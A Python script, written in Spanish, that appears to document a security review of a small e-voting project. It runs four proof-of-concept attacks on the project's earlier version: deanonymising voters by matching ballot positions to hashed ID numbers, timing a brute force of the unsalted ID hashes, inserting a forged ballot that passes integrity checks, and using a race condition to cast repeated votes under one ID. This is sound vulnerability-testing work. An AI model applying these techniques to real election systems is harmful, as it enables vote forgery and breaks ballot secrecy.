# Ataques A1 a A4 contra la version ANTERIOR a las correcciones (carpeta voto-seguro-main).
# Es la evidencia del analisis de seguridad original. Usa una carpeta temporal:
#   .venv/bin/python -I pruebas_seguridad/ataques_version_anterior.py ../voto-seguro-main /tmp/datos_ataque_v1
import os, sys, time, hashlib, threading, shutil, uuid
sys.path.insert(0, sys.argv[1])
import cripto, urna
D = sys.argv[2]; shutil.rmtree(D, ignore_errors=True)
urna.CARPETA_DATOS = D
urna.RUTA_VOTANTES = os.path.join(D,"votantes.json"); urna.RUTA_URNA = os.path.join(D,"urna.json"); urna.RUTA_ELECCION = os.path.join(D,"eleccion.json")
priv, pub = cripto.generar_claves(); urna.iniciar_eleccion()
votos = [("52601815-7","Pablo Palacios"),("90830166-1","Walter Flores"),("13186091-3","Derian Reyes")]
for d,c in votos: urna.emitir_voto(d,c,pub)

print("== A1: enlazar votante <-> voto por posicion ==")
U = urna.leer_urna(); V = urna.leer_json(urna.RUTA_VOTANTES, [])
def dui_desde_hash(h, candidatos):
    for d in candidatos:
        if cripto.calcular_hash(urna.limpiar_dui(d)) == h: return d
for i,(h,p) in enumerate(zip(V,U)):
    print(f"  posicion {i}: DUI={dui_desde_hash(h,[x for x,_ in votos])} -> voto={cripto.descifrar_voto(p,priv)}")

print("== A2: velocidad de fuerza bruta del hash del DUI (sin sal) ==")
N=1_000_000; t=time.time()
for n in range(N):
    hashlib.sha256(f"{n:08d}0".encode()).digest()
r=N/(time.time()-t); print(f"  {r:,.0f} hashes/s en Python puro -> 10^8 DUIs posibles en {1e8/r/60:.1f} min (1 nucleo)")

print("== A3: meter un voto falso que pasa todas las verificaciones ==")
paq,_ = cripto.cifrar_voto("Walter Flores", pub)   # solo hace falta la clave PUBLICA
urn = urna.leer_urna(); e = {"papeleta":uuid.uuid4().hex[:8].upper(), **paq}; e["hash"]=urna.hash_de_entrada(e); urn.append(e); urna.escribir_json(urna.RUTA_URNA, urn)
vs = urna.leer_json(urna.RUTA_VOTANTES, []); vs.append(hashlib.sha256(b"x").hexdigest()); urna.escribir_json(urna.RUTA_VOTANTES, vs)
urna.cerrar_eleccion(); res = urna.escrutinio(priv)
print("  integridad malas:", urna.verificar_integridad(), "| conteo:", res["conteo"], "| registrados/contados/votantes:", res["registrados"],res["contados"],res["votantes"], "| errores:", res["errores"])

print("== A4: condicion de carrera, mismo DUI en 20 hilos a la vez ==")
urna.iniciar_eleccion(); b=threading.Barrier(20); ok=[]
def f():
    b.wait(); ok.append(urna.emitir_voto("39099603-2","Pablo Palacios",pub)[0])
ts=[threading.Thread(target=f) for _ in range(20)]; [t.start() for t in ts]; [t.join() for t in ts]
print(f"  votos aceptados: {sum(ok)} | papeletas en urna: {urna.total_votos()} | votantes: {urna.total_votantes()}")
